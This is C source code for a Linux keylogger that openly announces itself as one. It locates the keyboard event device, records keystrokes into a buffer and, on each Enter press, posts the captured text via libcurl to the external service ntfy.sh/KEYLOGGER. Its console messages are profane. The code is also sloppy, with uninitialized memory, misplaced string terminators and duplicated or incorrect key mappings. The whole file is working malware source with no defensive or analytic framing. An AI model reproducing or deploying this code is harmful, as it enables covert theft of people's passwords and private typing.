#include <linux/limits.h>
#include <stdio.h>
#include <fcntl.h>
#include <stdlib.h>
#include <linux/input.h>
#include <unistd.h>
#include <string.h>
#include <stdio.h>
#include <string.h>
#include <curl/curl.h>
#include <dirent.h>
#include <limits.h>
#include <errno.h>

char *find_din_rab_l_keyboard_device() {
    const char *dir_path = "/dev/input/by-id";
    DIR *dir = opendir(dir_path);
    if(!dir) {
        perror("FAILEDD TO OPENNN /dev/input/by-id");
        return NULL;
    }

    struct dirent *entry;
    char full_symlink[PATH_MAX];

    if (dir) {
        while((entry = readdir(dir)) != NULL) {
        if(strstr(entry->d_name, "-event-kbd") != NULL) {
            snprintf(full_symlink, sizeof(full_symlink), "%s/%s", dir_path, entry->d_name);


            char *resolved_path = realpath(full_symlink, NULL);
            if (resolved_path != NULL) {
                closedir(dir);
                printf("\nTHE FUCKING PATHHH : %s\n", resolved_path);
                return resolved_path;
            }
        }
    }

      closedir(dir);

    }
    return NULL;    

}


int main(void) {
  int capacity = 10;
  char *s = malloc(sizeof(char) * capacity);
  int current_len = strlen(s);
  char *kbd_path = find_din_rab_l_keyboard_device();
  
    
  if (kbd_path) {
        printf("FOUNDD DIN RABBB L KEYBOARDD FILE AT : %s\n", kbd_path);
    } else {
        printf("Keyboard device not found.\n");
    }



	printf("KEYLOGGER DIN RABBB ACTIVEE LET'SS STARTT THE FUCKING CHAOSSS.....\n");

	int fd = open(kbd_path, O_RDONLY,0);
  printf("THE PATH : %s\n", kbd_path);
	printf("Opened file descriptor : %d\n", fd);

	struct input_event ie;

	while(fd != -1){
		read(fd, &ie, sizeof(ie));

		if (ie.type != EV_KEY) continue;
		if (ie.value != 1) continue;

		if (ie.code >= 2 && ie.code <= 10) {
			printf(" %d\n", ie.code-1);
		} else if (ie.code == 11) {
			printf("0\n");
		}
		else if (ie.code == KEY_A) {printf("A"); 
        if(current_len + 1 >= capacity) {
          capacity *= 2;
          s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'A';
        s[current_len + 1] = '\0';
    }
		else if (ie.code == KEY_B) {
        if(current_len + 1 >= capacity) {
          capacity *= 2;
          s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'B';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_C) { 
        if(current_len + 1 >= capacity) {
          capacity *= 2;
          s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'C';
        s[current_len + 1] = '\0';

    }
		else if(ie.code == KEY_D) { 
        if(current_len + 1 >= capacity) {
          capacity *= 2;
          s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'D';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_E) {
        if(current_len + 1 >= capacity) {
          capacity *= 2;
          s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'E';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_D) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'D';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_R) { 
       if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'R';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_T) {
       if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'T';
        s[current_len + 1] = '\0';

    }
		else if(ie.code == KEY_Y) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'Y';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_U) {
       if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'U';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_I) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'I';
        s[current_len + 1] = '\0';  

    }
		else if(ie.code == KEY_O) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'O';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_P) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'P';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_Q) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'Q';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_S) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'S';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_F) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'F';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_G) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'G';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_H) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'H';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_J) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'J';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_K) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'K';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_L) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'L';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_M) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'M';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_W) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'W';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_X) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'X';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_C) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'C';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_V) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'V';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_B) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
      }
        s[current_len++] = 'B';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == KEY_N) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
      }
        s[current_len++] = 'N';
        s[current_len + 1] = '\0';
 
    }
		else if(ie.code == KEY_SPACE) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = ' ';
        s[current_len + 1] = '\0';
    }

    else if(ie.code ==KEY_BACKSPACE) { 
        if (current_len > 0) {
           current_len--;
           s[current_len] = '\0'; 
        }
    }
		else if(ie.code == 13) { 
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '=';
        s[current_len + 1] = '\0';

    }
		else if(ie.code == 51) { 
      printf(".");
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '.';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == 5) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '(';
        s[current_len + 1] = '\0';

    }
		else if(ie.code == 12) { 
      printf(")"); 
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = ')';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == 4) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '{';
        s[current_len + 1] = '\0';
    }
		else if(ie.code == 13) {
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '}';
        s[current_len + 1] = '\0';

    }
		else if(ie.code == 1) {
      printf("\n ESC \n");
    }
		else if(ie.code == 52) { 
      if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = ':';
        s[current_len + 1] = '\0';
    }
    else if(ie.code == 29) {
        printf("CTRL");
    }
    else if(ie.code == 40) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = '%';
        s[current_len + 1] = '\0';
    }
		
    // THE ENTER KEY :
		else if(ie.code == KEY_ENTER) { 
      printf("\n Enter\n");
      CURL *curl;
      CURLcode result;
      result = curl_global_init(CURL_GLOBAL_DEFAULT);    
      if (result != CURLE_OK) {
         printf("THERE IS A FUCKING PROBLEMM DIN RABIKK"); 
         return (int)result;
      }

      curl = curl_easy_init();

      if(curl) {
             printf("SERVER IS FUCKING READYY TO SENDD FUCKINGG DATAAA\n");     
             printf("THIS IS THE STRING U FUCKING ENTERRR : %s\n", s);
             curl_easy_setopt(curl, CURLOPT_URL, "ntfy.sh/KEYLOGGER");
             curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long) strlen(s));
             curl_easy_setopt(curl, CURLOPT_POSTFIELDS, s);

             result = curl_easy_perform(curl);
             if(result != CURLE_OK) {
                fprintf(stderr, "FAMAA DIN RABBB PROBLEMM FIII CURL_EASY PERFORM : %s\n", curl_easy_strerror(result));
             }        

             curl_easy_cleanup(curl);
         }
         curl_global_cleanup();
         current_len = 0;
         s[0] = '\0';
    }
    else if(ie.code == 39) {
        if(current_len + 1 >= capacity) {
         capacity *= 2;
         s = realloc(s, capacity * sizeof(char));
        }
        s[current_len++] = 'M';
        s[current_len + 1] = '\0';
    }
    else {printf("Key pressed : %d\n", ie.code);}
		fflush(stdout);
		
    }
	if (fd == -1) {
    printf("Error opening file: %s (Errno: %d)\n", strerror(errno), errno);
    return 1;
	}

}
